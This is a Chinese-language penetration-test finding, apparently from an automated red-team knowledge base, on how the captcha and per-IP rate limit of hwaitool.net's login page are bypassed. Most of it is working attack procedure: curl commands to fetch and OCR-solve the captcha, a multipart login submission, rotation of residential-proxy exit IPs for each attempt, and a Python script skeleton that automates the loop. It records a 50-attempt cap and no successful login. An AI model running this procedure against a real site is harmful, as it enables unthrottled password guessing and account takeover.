# hwaitool.net /login：图形码 OCR + 限速仅按源 IP → 防自动化控制整体失效

## 结论（一句话）

`/login` 的两层防自动化控制叠加后等效为零：

1. **图形码层**：5 位字母数字 PNG（320x112、无噪点无干扰线），ddddocr 1.6.1 稳定识别。本轮 **16/16 解出且 16/16 被服务端接受**（全部落 `login_invalid`，0 次 `captcha_invalid`）。
2. **限速层**：`login_rate_limited` 经实测**只按源 IP 滑动窗口计数**（约 6–8 次失败/窗口），与账号名、用户名存在性、全局状态均无关。**per-sid 出口轮换后 16/16 全部 `login_invalid`、`rate_limited` 出现 0 次**（本轮共 17 个不同出口 IP）。

⇒ 从任意自有出口池可以固定成本、无限速地对 `/login` 做在线口令验证。目标不泄露用户名存在性（不存在用户与真实用户同构），因此不是枚举 oracle，但口令面本身失去任何速率约束。

> 本条与同靶 `kb#27864`（`hwaitool.net-api-auth-captcha-两步取图协议-5-位-png-ddddocr-4-4`）的分工：
> 27864 覆盖**图形码两步协议 + OCR 过闸 + 三态错误码**；本条覆盖**限速维度**以及"两层叠加后整体失效"的最终裁定。
> 27864 中"想加速只能换出口 IP"只是推断，本条用 17 个出口 / 16 次提交给出了实测证明。协议细节不要重复手搓，直接用 27864 的脚本。

## 前置条件

- `pip install ddddocr`（实测 1.6.1）
- 可切换出口 IP 的代理池（实测 per-sid 形态：`http://<user>-sid-<8hex>-t-15:<pw>@us.arxlabs.io:3010`，换 sid 即换出口）
- 零账号、零 Cookie、零 Authorization 起步
- 每轮提交必须重新取图：挑战 Cookie 一次性、Max-Age=180
- 串行提交（本任务单发间隔 ≥0.5s，无并发）；总量按授权红线控制（本任务累计 50 次为硬上限，只做定向弱凭据）
- 注意：平台 mitm 代理对该域会 TLS EOF/改写响应（假阴性）。要么 `--noproxy '*'` 直连，要么走上述按 sid 轮换的住宅代理

## 复现步骤

### 0) 基线：确认登录页形态与 Server Action id

```bash
curl -sS -k --noproxy '*' -D hdr.txt -o login.html "https://hwaitool.net/login"
# 200 / 35476B；HTML 含：
#   <form class="glass-auth-form" action="" encType="multipart/form-data" method="POST">
#   隐藏域 agentCode=hw、agentDomainMode=1
#   action id: $ACTION_ID_40f838892889d6af42e009c1966638530e78b4b17c（随构建轮换，必须现取）
grep -oE '\$ACTION_ID_[0-9a-f]+' login.html | head -1
```

### 1) 每发之前先确认出口 IP（这是本条的核心判据）

```bash
curl -sS -k --noproxy '*' "https://hwaitool.net/cdn-cgi/trace" | grep -E '^(ip|loc)='
# 例：ip=50.71.83.17 / loc=US（经 per-sid 代理时返回代理出口）
```

> 走 per-sid 代理时把 `--noproxy '*'` 换成 `-x http://<user>-sid-<8hex>-t-15:<pw>@us.arxlabs.io:3010`，
> 并在每次提交前换一个未使用过的 sid，确认 `ip=` 已变化。

### 2) 两步取图（HEAD 取服务端时钟 → GET 取图 + 挑战 Cookie）

```bash
# 2.1 HEAD 只拿服务端毫秒时钟，不受 GET 侧 429 限制
curl -sS -k -D h.txt -o /dev/null -X HEAD \
  "https://hwaitool.net/api/auth/captcha?purpose=login&clock=$(openssl rand -hex 16)"
TS=$(grep -i '^x-captcha-server-time:' h.txt | tr -d '\r' | awk '{print $2}')

# 2.2 GET 取 PNG；id 前缀必须用服务端时钟，后缀任意 32hex
curl -sS -k -c ck.txt -b ck.txt -D h2.txt -o cap.png \
  "https://hwaitool.net/api/auth/captcha?purpose=login&id=${TS}_$(openssl rand -hex 16)"
# 200 / image/png / 14151–16748B
# Set-Cookie: bebei_captcha_login_a_hCgV_VRkD1czYXinmPdl=<JWT>; Path=/; Max-Age=180; Secure; HttpOnly; SameSite=lax
```

### 3) OCR

```bash
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"
# 期望 5 位字母数字，如 38z7a / j2k6q / Cnrw9 / g3ktr
```

### 4) multipart Server Action 提交（同一 Cookie 罐）

```
POST /login HTTP/2
Host: hwaitool.net
Origin: https://hwaitool.net
Referer: https://hwaitool.net/login
Cookie: bebei_captcha_login_a_hCgV_VRkD1czYXinmPdl=<上一步 JWT>
Content-Type: multipart/form-data; boundary=<随机>

$ACTION_ID_<从 /login 现取的 hash>=""
agentCode=hw
agentDomainMode=1
login=<用户名>
password=<口令>
captcha=<OCR 结果>
```

```bash
curl -sS -k -b ck.txt -c ck.txt -D resp.txt -o /dev/null \
  -X POST "https://hwaitool.net/login" \
  -H 'Origin: https://hwaitool.net' -H 'Referer: https://hwaitool.net/login' \
  -F "\$ACTION_ID_<hash>=" -F 'agentCode=hw' -F 'agentDomainMode=1' \
  -F "login=<用户名>" -F "password=<口令>" -F "captcha=<OCR结果>"
```

### 5) 判定（只看 303 的 error 参数，不看 200/303 本身）

| 响应 | 含义 |
|---|---|
| `303 Location: /login?error=login_invalid` | **码关已过**，服务端进入口令比对；挑战 Cookie 被 `Max-Age=0` 消费 |
| `303 Location: /login?error=captcha_invalid` | 码值真的错（OCR 失败） |
| `303 Location: /login?error=captcha_required` | 挑战 Cookie 缺失/过期/未同罐 |
| `303 Location: /login?error=login_rate_limited` | **仅该源 IP 的滑窗已满**，不消费挑战 Cookie；换出口即恢复 |

本轮实测：17 个不同出口 IP、16 次真实提交 → **16/16 `login_invalid`，0 次 `rate_limited`，0 次 `captcha_invalid`**；
单次时延 0.61–2.43s，无 tarpit 特征；所有响应 `bebei_admin_session` 恒为 `=; Path=/; Expires=Thu, 01 Jan 1970` 清除态。

### 6) 必须做的维度反证（否则会把"IP 滑窗"误判成"账号锁定"或"全局锁定"）

1. **账号维度**：同一账号（如 admin）在上一轮同一 IP 已累计失败 ≥8 次；换一个全新出口再投 → 仍是 `login_invalid`，不是锁定/限速。⇒ 不是账号级锁定。
2. **全局维度**：同一时刻、15 个不同出口各投 1 组 → 全部 `login_invalid`、零 `rate_limited`。⇒ 不是全局桶。
3. **IP 维度阳性对照**：同一饱和 IP 上继续投，第 6–8 次即转 `login_rate_limited`；换出口立刻回到 `login_invalid`。⇒ 严格按源 IP 滑窗。

### 7) 参考脚本骨架（per-sid 轮换）

```python
import subprocess, random, string, time, json

PROXY = "http://{user}-sid-{sid}-t-15:{pw}@us.arxlabs.io:3010"

def egress_ip(proxy):
    out = subprocess.run(
        ["curl", "-sS", "-k", "-x", proxy, "https://hwaitool.net/cdn-cgi/trace"],
        capture_output=True, text=True, timeout=25).stdout
    return dict(l.split("=", 1) for l in out.splitlines() if "=" in l).get("ip")

def new_sid():
    return "".join(random.choice("0123456789abcdef") for _ in range(8))

# 每一发：
#   1. proxy = PROXY.format(user=USER, sid=new_sid(), pw=PW)
#   2. 记录 egress_ip(proxy)
#   3. HEAD /api/auth/captcha?purpose=login&clock=<32hex> -> x-captcha-server-time
#   4. GET  /api/auth/captcha?purpose=login&id=<ts>_<32hex> -> cap.png + 挑战 Cookie
#   5. OCR -> captcha
#   6. POST /login（multipart，$ACTION_ID 现取，Origin/Referer 同源，同一 cookie jar）
#   7. 解析 303 的 error；统计 login_invalid / captcha_invalid / captcha_required / login_rate_limited
#   8. 单发间隔 >= 0.5s（建议 1.5–2s），串行
```

## 判据（缺一不可）

1. `/login` 200 且能现取到 `$ACTION_ID_<hash>`（写死旧值会失效）
2. HEAD 回 `x-captcha-server-time`，GET 回 `image/png` + `bebei_captcha_login_*` 挑战 Cookie
3. OCR 结果提交后落 `login_invalid` 而非 `captcha_invalid`（且三态对照成立：错码→`captcha_invalid`、无 Cookie→`captcha_required`）
4. **换出口 IP 后同一组凭据仍落 `login_invalid`、`rate_limited` 计数为 0**（判据核心：limit 是 per-IP 而非 per-account/global）
5. 同一饱和 IP 上能复现 `login_rate_limited`（否则无法证明"换 IP 前确实被限"）

## 失败时的常见原因

- **走平台 mitm 代理** → 该域 TLS EOF / 响应被改写 → 全阴性假结论。改 `--noproxy '*'` 直连，或用可用的 per-sid 住宅代理。
- **没换出口就在同一 IP 连打** → 第 6–8 次撞 `login_rate_limited`，把"限速"误判成"通道不可用/码不对"。
- **只测了同一 IP 就下结论"IP 限速不可绕过"** → 必须至少用两个独立出口做对照。
- **每轮未重新取图** → 挑战 Cookie 一次性、180s 过期 → `captcha_required`。
- **把 `login_invalid` 当成"验证码错误"** → `login_invalid` 是口令错误；验证码错是 `captcha_invalid`。
- **`$ACTION_ID` 抄死值** → 构建轮换后提交无效，必须从当次 `/login` HTML 现取。
- **漏 `Origin` / `Referer`** → 软同源校验拒绝。
- **把 XFF / X-Real-IP 伪造当成换桶手段** → 本轮**未验证**该维度；已验证的是真实出口 IP 轮换。不要把未验证的结论写进报告。
- **并发猛打** → 既违反授权红线，也会触发边缘层风控，把 per-IP 判据搅乱。串行。

## 边界（本轮实际做了什么）

- 累计 50 次提交（上一轮 34 + 本轮 16），全部为定向弱凭据（7 个口令 × 8 类用户名），未投字典、无并发、无 DoS、未写任何数据、未改口令
- 16/16 为真实 Server Action 提交，出口 IP 由 `/cdn-cgi/trace` 逐次读回
- 全程零成功会话，未获得任何立足点
- 目标不泄露用户名存在性：不存在用户与真实用户返回完全同构，不构成枚举 oracle
- 原始矩阵落盘：`/root/artex/data/tasks/220/i94525/work/{run16_result.json,retry3_result.json,matrix.csv,baseline.json,egress_sid.json}`